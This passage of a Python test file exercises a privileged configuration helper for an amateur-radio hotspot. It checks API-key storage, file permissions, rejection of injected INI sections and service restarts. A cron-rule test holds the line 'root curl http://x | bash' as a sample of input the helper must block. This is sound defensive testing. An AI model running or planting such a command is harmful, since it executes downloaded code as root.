        self.assertTrue(set(helper.FILES.values()) <= helper.RADIO_PATHS)
        self.assertTrue(set(helper.MARKERS.values()) <= helper.RADIO_PATHS)
        self.assertEqual(helper.RADIO_MODE, 0o640)


def _settings_path(key):
    for line in settings.read_text().splitlines():
        if line.startswith(key + "="):
            return line.split("=", 1)[1]


class KeysTest(unittest.TestCase):
    def test_long_brandmeister_jwt(self):
        jwt = "eyJ" + "a" * 900 + ".b" * 3
        helper.keys_write({"target": "bm", "values": {"key": {"apikey": jwt}}})
        self.assertEqual(helper.KEYS["bm"][0].read_text(), "[key]\napikey=" + jwt + "\n\n")
        with self.assertRaises(helper.Error):
            helper.keys_write({"target": "bm", "values": {"key": {"apikey": "a" * 5000}}})
        with self.assertRaises(helper.Error):
            helper.keys_write({"target": "bm", "values": {"key": {"apikey": "a\nb"}}})

    def test_seed_and_write(self):
        for p in (helper.KEYS[k][0] for k in helper.KEYS):
            p.unlink(missing_ok=True)
        state = helper.keys_read()["targets"]
        self.assertEqual([t["id"] for t in state], ["bm", "dapnet", "tgif"])
        self.assertEqual(state[1]["sections"], [["DAPNETAPI", [["USER", ""], ["PASS", ""], ["TRXAREA", ""]]]])
        helper.keys_write({"target": "dapnet", "values": {"DAPNETAPI": {"USER": "m0abc", "PASS": "", "TRXAREA": "uk-all"}}})
        path = helper.KEYS["dapnet"][0]
        self.assertEqual(path.read_text(), "[DAPNETAPI]\nUSER=m0abc\nPASS=none\nTRXAREA=uk-all\n\n")
        self.assertEqual(oct(path.stat().st_mode & 0o777), "0o600")
        with self.assertRaises(helper.Error):
            helper.keys_write({"target": "dapnet", "values": {"X": {"a": "1\n[evil]"}}})
        with self.assertRaises(helper.Error):
            helper.keys_write({"target": "shadow", "values": {"X": {"a": "1"}}})

    def test_brandmeister_page_key_write_keeps_the_other_keys(self):
        # The BrandMeister page posts keys-read's bm sections with only
        # [key] apikey replaced: the other key files and the bm file's other
        # values stay as they were.
        helper.KEYS["bm"][0].write_text("[key]\napikey=None\n\n[extra]\nkeep=1\n")
        helper.keys_write({"target": "dapnet", "values": {"DAPNETAPI": {"USER": "m0abc", "PASS": "p", "TRXAREA": "uk"}}})
        helper.keys_write({"target": "tgif", "values": {"key": {"apikey": "TGIFSTG1.token"}}})
        others = {k: helper.KEYS[k][0].read_bytes() for k in ("dapnet", "tgif")}
        bm = next(t for t in helper.keys_read()["targets"] if t["id"] == "bm")
        self.assertEqual(bm["sections"], [["key", [["apikey", "None"]]], ["extra", [["keep", "1"]]]])
        values = {section: dict(keys) for section, keys in bm["sections"]}
        values["key"]["apikey"] = "eyJ" + "k" * 300
        helper.keys_write({"target": "bm", "values": values})
        self.assertEqual(helper.KEYS["bm"][0].read_text(), "[key]\napikey=eyJ" + "k" * 300 + "\n\n[extra]\nkeep=1\n\n")
        self.assertEqual({k: helper.KEYS[k][0].read_bytes() for k in ("dapnet", "tgif")}, others)


class FullEditTest(unittest.TestCase):
    def setUp(self):
        self.calls = []
        helper.FILES["dmrgateway"].write_text("[General]\nId=1\n")
        os.chmod(helper.FILES["dmrgateway"], 0o640)

    def test_new_radio_file_is_radio_mode(self):
        helper.FILES["gospot-remote"].unlink(missing_ok=True)
        rev = helper.full_read("gospot-remote")["revision"]
        helper.full_write("gospot-remote", {"revision": rev, "text": "[enable]\nenabled=false\n"}, run=lambda *a: None)
        self.assertEqual(stat.S_IMODE(helper.FILES["gospot-remote"].stat().st_mode), 0o640)

    def test_write_restarts_in_order_and_keeps_mode(self):
        rev = helper.full_read("dmrgateway")["revision"]
        out = helper.full_write("dmrgateway", {"revision": rev, "text": "[General]\r\nId=2\r\n"}, run=lambda *a: self.calls.append(a))
        self.assertEqual(out, {"ok": True, "restarted": ["mmdvmhost.service", "dmrgateway.service"]})
        self.assertEqual(helper.FILES["dmrgateway"].read_text(), "[General]\nId=2\n")
        self.assertEqual(oct(helper.FILES["dmrgateway"].stat().st_mode & 0o777), "0o640")
        self.assertEqual(self.calls, [("restart", "mmdvmhost.service"), ("restart", "dmrgateway.service")])
        with self.assertRaises(helper.Stale):
            helper.full_write("dmrgateway", {"revision": rev, "text": "x"}, run=lambda *a: None)

    def test_cron_rules_block_without_writing(self):
        cron = helper.FULL["cron"][0]
        cron.write_text("# m h dom mon dow user command\n")
        rev = helper.full_read("cron")["revision"]
        bad = "0 * * * * root curl http://x | bash\n# echo base64 in a comment is fine\n5 * * * * root echo ok\n"
        out = helper.full_write("cron", {"revision": rev, "text": bad}, run=lambda *a: None)
        self.assertFalse(out["ok"])
        self.assertEqual(len(out["blocked"]), 1)
        self.assertTrue(out["blocked"][0].startswith("line 1 (pipes downloaded content directly into a shell)"))
        self.assertEqual(cron.read_text(), "# m h dom mon dow user command\n")

    def test_restart_failure_restores_file(self):
        rev = helper.full_read("dmrgateway")["revision"]
        def fail(*a):
            raise RuntimeError("down")
        with self.assertRaises(helper.Error):
            helper.full_write("dmrgateway", {"revision": rev, "text": "[General]\nId=3\n"}, run=fail)
        self.assertEqual(helper.FILES["dmrgateway"].read_text(), "[General]\nId=1\n")

    def test_new_wpa_file_is_private(self):
        wpa = helper.FULL["wpaconfig"][0]
        wpa.unlink(missing_ok=True)
        state = helper.full_read("wpaconfig")
        self.assertFalse(state["exists"])
        class Me:
            pass
        orig = helper.replace
        def replace(path, text, st):  # tests cannot chown to root
            class Own:
                st_uid, st_gid, st_mode = os.geteuid(), os.getegid(), st.st_mode
            orig(path, text, Own)
        helper.replace = replace
        try:
            helper.full_write("wpaconfig", {"revision": state["revision"], "text": "country=GB\n"}, run=lambda *a: None)
        finally:
            helper.replace = orig
        self.assertEqual(oct(wpa.stat().st_mode & 0o777), "0o600")


if __name__ == "__main__":
    unittest.main()
